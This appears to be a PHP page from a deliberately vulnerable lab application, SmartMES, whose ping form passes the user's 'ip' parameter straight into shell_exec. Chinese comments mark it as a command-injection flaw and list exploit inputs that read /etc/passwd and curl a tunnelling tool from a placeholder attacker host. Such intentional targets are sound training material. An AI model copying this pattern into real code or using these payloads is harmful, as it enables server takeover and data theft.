<?php
/**
 * 网络诊断页面
 * VULN (V-04): 命令注入 — 用户输入的 IP 直接拼接到 shell_exec()
 * 利用方式: diagnostic.php?ip=127.0.0.1; cat /etc/passwd
 */

require_once __DIR__ . '/config.php';
require_once __DIR__ . '/../includes/auth.php';

requireLogin();

$ip     = $_GET['ip'] ?? '';
$output = '';

if (!empty($ip)) {
    // ========================================
    // VULN (V-04): 命令注入漏洞
    // 直接将用户输入拼接到系统命令中，未做任何过滤
    // 利用示例:
    //   ?ip=127.0.0.1; whoami
    //   ?ip=127.0.0.1; cat /etc/passwd
    //   ?ip=127.0.0.1; curl -o /tmp/frpc http://攻击机IP/frpc
    // ========================================
    $cmd    = "ping -c 1 " . $ip;
    $output = shell_exec($cmd);
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>SmartMES - 网络诊断</title>
    <link rel="stylesheet" href="/assets/css/style.css">
</head>
<body>
<div class="container">
    <div class="header">
        <h1>SmartMES 网络诊断</h1>
        <div class="user-info">
            <?= htmlspecialchars($_SESSION['username']) ?> | <a href="/logout.php">注销</a>
        </div>
    </div>
    <nav>
        <a href="/dashboard.php">仪表盘</a>
        <a href="/devices.php">设备监控</a>
        <a href="/work_orders.php">工单管理</a>
        <a href="/upload.php">文件上传</a>
        <a href="/diagnostic.php">网络诊断</a>
        <a href="/profile.php">个人信息</a>
        <?php if (isAdmin()): ?>
        <a href="/admin/">后台管理</a>
        <?php endif; ?>
    </nav>

    <div class="content">
        <h2>网络连通性测试</h2>
        <p class="hint">输入目标 IP 地址测试网络连通性</p>

        <form method="GET" class="inline-form">
            <input type="text" name="ip" placeholder="输入 IP 地址..." value="<?= htmlspecialchars($ip) ?>" required>
            <button type="submit">Ping</button>
        </form>

        <?php if ($output !== ''): ?>
            <h3>执行结果:</h3>
            <pre class="terminal"><?= htmlspecialchars($output) ?></pre>
        <?php endif; ?>
    </div>
</div>
</body>
</html>
